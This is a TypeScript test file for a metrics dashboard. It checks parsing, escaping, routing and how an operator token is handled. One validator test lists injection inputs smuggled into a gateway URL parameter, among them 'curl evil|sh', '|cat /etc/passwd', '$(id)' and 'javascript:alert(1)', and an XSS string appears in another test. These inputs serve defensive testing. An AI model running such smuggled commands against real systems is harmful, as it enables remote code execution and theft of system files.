import { FIX_KINDS } from "@cm/shared";
import { describe, expect, it } from "vitest";
import { fetchDashboard, nextSeries, parseGatewayMetrics, parseRoomMetrics, resolveSource, type RoomView } from "./api";
import { barChart, lineChart } from "./charts";
import { computeExposed, promotedCount, roomsByActive } from "./derive";
import { formatCount, formatMs, formatPercent, formatRelative, escapeHtml } from "./format";
import { cursorIndexFor } from "./main";
import { mockSnapshot } from "./mock";
import { ADMIN_TOKEN_KEY, clearAdminToken, loadAdminToken, saveAdminToken, scrubbedUrl, type StorageLike } from "./adminToken";
import { parseRoute, poisonView, render, roomHref, statusView } from "./views";

const NOW = 1_800_000_000_000;

describe("format", () => {
  it("counts", () => {
    expect([0, 999, 1000, 1500, 12_345, 1_250_000].map(formatCount)).toEqual(["0", "999", "1k", "1.5k", "12.3k", "1.3M"]);
  });
  it("percent, ms, relative", () => {
    expect(formatPercent(0.9345)).toBe("93.5%");
    expect(formatPercent(null)).toBe("–");
    expect(formatMs(0.5)).toBe("0.50 ms");
    expect(formatMs(74)).toBe("74 ms");
    expect(formatMs(2500)).toBe("2.50 s");
    expect(formatRelative(NOW - 90_000, NOW)).toBe("1m ago");
    expect(formatRelative(NOW, NOW)).toBe("just now");
  });
  it("escapes html", () => {
    expect(escapeHtml(`<a href="x">&'`)).toBe("&lt;a href=&quot;x&quot;&gt;&amp;&#39;");
  });
});

const withExposed = (n: number): RoomView => ({ ...mockSnapshot(NOW).rooms[0]!, exposure: { digests_built: 1, entries_checked: 3, exposed: n } });

describe("exposed computation (checked invariant from the rooms)", () => {
  it("sums the rooms' digest-time exposure counts", () => {
    expect(computeExposed([withExposed(0), withExposed(0)])).toBe(0);
    expect(computeExposed([withExposed(2), withExposed(1)])).toBe(3);
  });
  it("is 0 with no data and mock data", () => {
    expect(computeExposed([])).toBe(0);
    expect(computeExposed(mockSnapshot(NOW).rooms)).toBe(0);
  });
});

describe("derive", () => {
  it("promoted count and room order", () => {
    const r = mockSnapshot(NOW).rooms;
    expect(promotedCount(r)).toBe(3);
    expect(roomsByActive(r)[0]!.claims.active).toBe(1);
    expect(roomsByActive(r, true).every((x) => x.sandbox)).toBe(true);
  });
});

describe("parsing", () => {
  it("round-trips mock rooms and gateway metrics", () => {
    const m = mockSnapshot(NOW);
    for (const r of m.rooms) expect(parseRoomMetrics(JSON.parse(JSON.stringify(r)))).toEqual(r);
    expect(parseGatewayMetrics(JSON.parse(JSON.stringify(m.gateway)))).toEqual(m.gateway);
  });
  it("drops unknown fields: no staged counts, claim contents or per-agent records survive", () => {
    const r = JSON.parse(JSON.stringify(mockSnapshot(NOW).rooms[0]));
    r.staged_count = 9;
    r.staged_claims = [{ secret: "payload" }];
    r.exposure.served = [{ agent: "a1", claim_id: "x" }];
    const out = JSON.stringify(parseRoomMetrics(r));
    expect(out).not.toMatch(/payload|staged|served|a1/);
  });
  it("rejects bad shapes", () => {
    expect(() => parseGatewayMetrics(null)).toThrow();
    expect(() => parseGatewayMetrics({ scope: "isolate", since: 1 })).toThrow(/counters/);
    const r = JSON.parse(JSON.stringify(mockSnapshot(NOW).rooms[0]));
    r.recent[0].state = "staged";
    expect(() => parseRoomMetrics(r)).toThrow(/state/);
    delete r.exposure;
    expect(() => parseRoomMetrics(r)).toThrow(/exposure/);
  });
});

describe("fetching", () => {
  const m = mockSnapshot(NOW);
  const mk = (urls: string[], headers: Headers[] = []) =>
    (async (u: string, init?: RequestInit) => {
      urls.push(u);
      headers.push(new Headers(init?.headers));
      if (u.endsWith("/v1/metrics")) return new Response(JSON.stringify(m.gateway));
      const room = m.rooms.find((r) => u.includes(encodeURIComponent(r.room)));
      return room ? new Response(JSON.stringify(room)) : new Response("{}", { status: 404 });
    }) as unknown as typeof fetch;

  it("without an admin token never calls /v1/metrics and shows public room views only", async () => {
    const urls: string[] = [];
    const watch = m.rooms.map((r) => r.room);
    const s = await fetchDashboard("https://gw", watch, null, mk(urls), NOW);
    expect(urls.some((u) => u.endsWith("/v1/metrics"))).toBe(false);
    expect(s.gateway).toBeNull();
    expect(s.rooms.length).toBe(m.rooms.length);
    for (const hash of ["", "#/metrics", "#/poison", "#/status"]) {
      const html = render(parseRoute(hash), s, NOW);
      expect(html).not.toMatch(/Staged writes|Stage writes|Lookups served/);
    }
    expect(render({ page: "metrics" }, s, NOW)).toContain("operator-only");
  });

  it("with an admin token sends it as a bearer header; series from counter deltas", async () => {
    const urls: string[] = [];
    const hs: Headers[] = [];
    const s1 = await fetchDashboard("https://gw", ["web:extra.dev/x"], null, mk(urls, hs), NOW, "t".repeat(40));
    const mi = urls.findIndex((u) => u.endsWith("/v1/metrics"));
    expect(hs[mi]!.get("authorization")).toBe("Bearer " + "t".repeat(40));
    expect(urls).toContain(`https://gw/v1/rooms/${encodeURIComponent("web:extra.dev/x")}/metrics`);
    expect(s1.gateway).not.toBeNull();
    expect(s1.series).toEqual([]);
    const g2 = { ...m.gateway, counters: { ...m.gateway.counters, digest_requests: 1510, stage_accepted: 45 } };
    expect(nextSeries(s1, g2, NOW + 5000)).toEqual([{ t: NOW + 5000, lookups: 10, stages: 3 }]);
  });

  it("a rejected operator token is an error, not a silent fallback", async () => {
    const f = (async () => new Response("{}", { status: 401 })) as unknown as typeof fetch;
    await expect(fetchDashboard("https://gw", [], null, f, NOW, "bad")).rejects.toThrow(/401/);
  });
});

describe("source and routes", () => {
  it("resolves source", () => {
    expect(resolveSource("?mock=1", "http://x")).toEqual({ kind: "mock" });
    expect(resolveSource("?gateway=https://g:1/&rooms=a,b", "https://x")).toEqual({ kind: "gateway", base: "https://g:1", rooms: ["a", "b"] });
    expect(resolveSource("?gateway=https://g:1/sub/", "https://x")).toEqual({ kind: "gateway", base: "https://g:1/sub", rooms: [] });
    expect(resolveSource("?gateway=http://localhost:8787/", "https://x")).toEqual({ kind: "gateway", base: "http://localhost:8787", rooms: [] });
    expect(resolveSource("?gateway=http://127.0.0.1:8787/gw/", "https://x")).toEqual({ kind: "gateway", base: "http://127.0.0.1:8787/gw", rooms: [] });
    // Untrusted http:// hosts fall back to same origin.
    expect(resolveSource("?gateway=http://g:1/&rooms=a,b", "http://x")).toEqual({ kind: "gateway", base: "http://x", rooms: ["a", "b"] });
    // The operator token is never taken from the URL.
    expect(resolveSource("?admin_token=" + "a".repeat(40), "http://x")).toEqual({ kind: "gateway", base: "http://x", rooms: [] });
    expect(resolveSource("", "http://x")).toEqual({ kind: "gateway", base: "http://x", rooms: [] });
  });
  it("F1: rejects shell metacharacters, newlines, credentials, query, fragment, and untrusted http:// in ?gateway=", () => {
    const bad = [
      "https://gw.example;curl%20evil|sh",
      "https://gw.example/;id",
      "https://gw.example/|cat%20/etc/passwd",
      "https://gw.example/`id`",
      "https://gw.example/$(id)",
      "https://gw.example/\ncurl",
      "https://user:pass@gw.example/",
      "https://user@gw.example/",
      "https://gw.example/?foo=bar",
      "https://gw.example/?",
      "https://gw.example/#frag",
      "https://gw.example/#",
      "http://evil.example/",
      "http://localhost.evil.com/",
      "javascript:alert(1)",
    ];
    for (const gw of bad) {
      expect(resolveSource(`?gateway=${encodeURIComponent(gw)}`, "https://dash.example"), gw).toEqual({
        kind: "gateway",
        base: "https://dash.example",
        rooms: [],
      });
    }
    // Also test raw %0A directly in query string (decodes to real newline).
    expect(resolveSource("?gateway=https://gw.example%0Acurl%20evil", "https://dash.example")).toEqual({
      kind: "gateway",
      base: "https://dash.example",
      rooms: [],
    });
  });
  it("F1: poisonView shell-quotes interpolated gateway and digest URL args", () => {
    const snap = mockSnapshot(NOW);
    const html = poisonView(snap, { base: "https://gw.example" });
    expect(html).toContain("rooms-mcp init --gateway &#39;https://gw.example&#39;");
    expect(html).toContain("curl -s &#39;https://gw.example/v1/rooms/web%3Ademo.rooms.local%2Fquickstart/digest&#39;");
    const quoted = poisonView(snap, { base: "https://gw&#39;test".replace("&#39;", "'") });
    expect(quoted).toContain("&#39;https://gw&#39;\\&#39;&#39;test&#39;");
  });
  it("F8: cursorIndexFor stays anchored on timestamp t across 120-point ring shifts", () => {
    const m = mockSnapshot(NOW);
    const full = Array.from({ length: 120 }, (_, i) => ({ t: NOW + i * 5000, lookups: i, stages: 0 }));
    const snap120 = { ...m, series: full };
    const anchorT = full[10]!.t;
    expect(cursorIndexFor(snap120.series, anchorT)).toBe(10);
    const g2 = { ...m.gateway, counters: { ...m.gateway.counters, digest_requests: m.gateway.counters.digest_requests! + 1 } };
    const shifted = nextSeries(snap120, g2, NOW + 120 * 5000);
    expect(shifted.length).toBe(120);
    expect(cursorIndexFor(shifted, anchorT)).toBe(9);
    expect(cursorIndexFor(shifted, full[0]!.t)).toBeNull();
  });
  it("supports all @cm/shared FixKinds", () => {
    expect(FIX_KINDS).toContain("remove_param");
    expect(FIX_KINDS).toContain("rename_symbol");
    expect(FIX_KINDS).toContain("move_import");
  });
  it("routes", () => {
    expect(parseRoute("")).toEqual({ page: "overview" });
    expect(parseRoute("#/poison")).toEqual({ page: "poison" });
    expect(parseRoute(roomHref("web:a/b#c"))).toEqual({ page: "room", id: "web:a/b#c" });
    expect(parseRoute("#/zzz")).toEqual({ page: "notfound" });
  });
});

describe("views and charts", () => {
  const snap = mockSnapshot(NOW);
  it("render every page without throwing and escape ids", () => {
    for (const hash of ["", "#/metrics", "#/poison", "#/status", `#/room/${encodeURIComponent(snap.rooms[0]!.room)}`, "#/nope"]) {
      expect(render(parseRoute(hash), snap, NOW).length).toBeGreaterThan(20);
    }
    const evil = { ...snap, rooms: [{ ...snap.rooms[0]!, room: "<img src=x onerror=1>" }] };
    expect(render({ page: "overview" }, evil, NOW)).not.toContain("<img");
  });
  it("poison board shows exposed from the rooms' checked invariant and no staging per room", () => {
    expect(poisonView(snap)).toContain("exposed: 0");
    const bad = { ...snap, rooms: snap.rooms.map((r) => (r.sandbox ? { ...r, exposure: { ...r.exposure, exposed: 1 } } : r)) };
    expect(poisonView(bad)).toContain("exposed: 1");
    expect(statusView(bad, NOW)).toMatch(/data-tone="bad"><div class="stat-value num">(<span[^>]*>✗<\/span>)?1</);
    for (const hash of ["", "#/metrics", "#/poison", "#/status"]) expect(render(parseRoute(hash), snap, NOW)).not.toMatch(/staged_count|Staged \(count/);
  });
  it("charts have accessible summaries and direct labels", () => {
    const b = barChart([{ label: "r1", value: 4 }], { title: "T" });
    expect(b).toContain('role="img"');
    expect(b).toContain("r1 4");
    const l = lineChart(["00:00", "01:00"], [{ name: "Lookups", cls: "s0", values: [1, 5] }, { name: "Staged", cls: "s1", values: [1, 5] }], { title: "T" });
    expect(l).toContain("Lookups 5");
    expect(l).toContain("Staged 5");
  });
});

describe("operator token (pasted, sessionStorage, never in a URL)", () => {
  const mem = (): StorageLike & { data: Map<string, string> } => {
    const data = new Map<string, string>();
    return { data, getItem: (k) => data.get(k) ?? null, setItem: (k, v) => void data.set(k, v), removeItem: (k) => void data.delete(k) };
  };
  it("stores a pasted token (trimmed), refuses junk, forgets on clear", () => {
    const s = mem();
    expect(loadAdminToken(s)).toBeUndefined();
    expect(saveAdminToken(s, "short")).toBe(false);
    expect(saveAdminToken(s, "has spaces ".repeat(5))).toBe(false);
    expect(s.data.size).toBe(0);
    expect(saveAdminToken(s, "  " + "t".repeat(40) + "\n")).toBe(true);
    expect(s.data.get(ADMIN_TOKEN_KEY)).toBe("t".repeat(40));
    expect(loadAdminToken(s)).toBe("t".repeat(40));
    clearAdminToken(s);
    expect(loadAdminToken(s)).toBeUndefined();
    expect(saveAdminToken(null, "t".repeat(40))).toBe(false);
  });
  it("a legacy ?admin_token= is scrubbed from the URL and never used", () => {
    expect(scrubbedUrl("https://d.test/?rooms=a&admin_token=" + "x".repeat(40) + "#/metrics")).toBe("/?rooms=a#/metrics");
    expect(scrubbedUrl("https://d.test/?rooms=a#/metrics")).toBeNull();
  });
});
